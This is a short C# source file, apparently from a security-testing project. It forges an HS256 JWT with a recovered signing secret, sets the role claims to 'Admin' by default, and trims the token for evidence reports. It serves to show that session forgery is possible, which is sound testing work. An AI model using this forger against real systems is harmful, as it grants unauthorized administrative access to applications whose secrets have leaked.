using System.Security.Cryptography;
using System.Text;
using System.Text.Json;

namespace RadTestSecurity.Api.Exploracao;

/// <summary>Monta um JWT HS256 com um segredo recuperado, para provar que dá para forjar sessão.</summary>
public static class ForjadorJwt
{
    private static string B64Url(byte[] aDados) =>
        Convert.ToBase64String(aDados).TrimEnd('=').Replace('+', '-').Replace('/', '_');

    public static string Forjar(string aSegredo, string aPapel = "Admin", string aNome = "radtest")
    {
        var cabecalho = B64Url(Encoding.UTF8.GetBytes("""{"alg":"HS256","typ":"JWT"}"""));
        var agora = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
        var corpo = B64Url(JsonSerializer.SerializeToUtf8Bytes(new Dictionary<string, object>
        {
            ["sub"] = "1",
            ["nameid"] = "1",
            ["nome"] = aNome,
            ["name"] = aNome,
            ["papel"] = aPapel,
            ["role"] = aPapel,
            ["iat"] = agora,
            ["nbf"] = agora - 30,
            ["exp"] = agora + 3600,
        }));

        var semAssinatura = $"{cabecalho}.{corpo}";
        using var hmac = new HMACSHA256(Encoding.UTF8.GetBytes(aSegredo));
        return $"{semAssinatura}.{B64Url(hmac.ComputeHash(Encoding.UTF8.GetBytes(semAssinatura)))}";
    }

    /// <summary>Corta o token para caber na evidência sem poluir.</summary>
    public static string Encurtar(string aToken) =>
        aToken.Length <= 60 ? aToken : $"{aToken[..30]}…{aToken[^20..]}";
}
